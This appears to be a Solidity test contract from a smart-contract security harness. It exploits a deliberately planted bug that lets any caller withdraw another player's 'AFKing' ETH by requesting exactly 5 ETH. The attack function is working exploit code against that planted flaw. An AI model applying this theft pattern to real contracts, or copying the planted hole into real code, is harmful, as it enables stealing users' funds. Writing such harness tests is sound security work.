// SPDX-License-Identifier: AGPL-3.0-only
pragma solidity 0.8.38;

import {Goal, IBreak, IWorld} from "../Break.sol";
import {IDegenerusGame, MintPaymentKind} from "../../contracts/interfaces/IDegenerusGame.sol";

/// @notice For the planted build only. Anyone can withdraw another account's AFKing ETH by asking for 5 ETH exactly. Must be BROKEN: High.
contract PlantedTake is IBreak {
    function goal() external pure returns (Goal) { return Goal.Take; }

    function attack(IWorld world) external {
        address game = world.addr("GAME");
        world.playDays(9);
        address me = world.wallet("me");
        world.fund(me, 1 ether);
        require(world.playerDeposits(0, 5 ether), "deposit");
        (bool ok,) = world.act(me, game, 0, abi.encodeWithSignature("withdrawAfkingFunding(uint32,uint256)", _id(game, world.player(0)), 5 ether));
        require(ok, "withdraw");
    }

    function _id(address game, address who) internal view returns (uint32) {
        return IDegenerusGame(game).walletIdOf_g3120(who);
    }

    function _buy(address) internal pure returns (bytes memory) {
        return abi.encodeCall(IDegenerusGame.purchaseOrderFor, (0, 400, 0, bytes32(0), MintPaymentKind.DirectEth, false));
    }
}
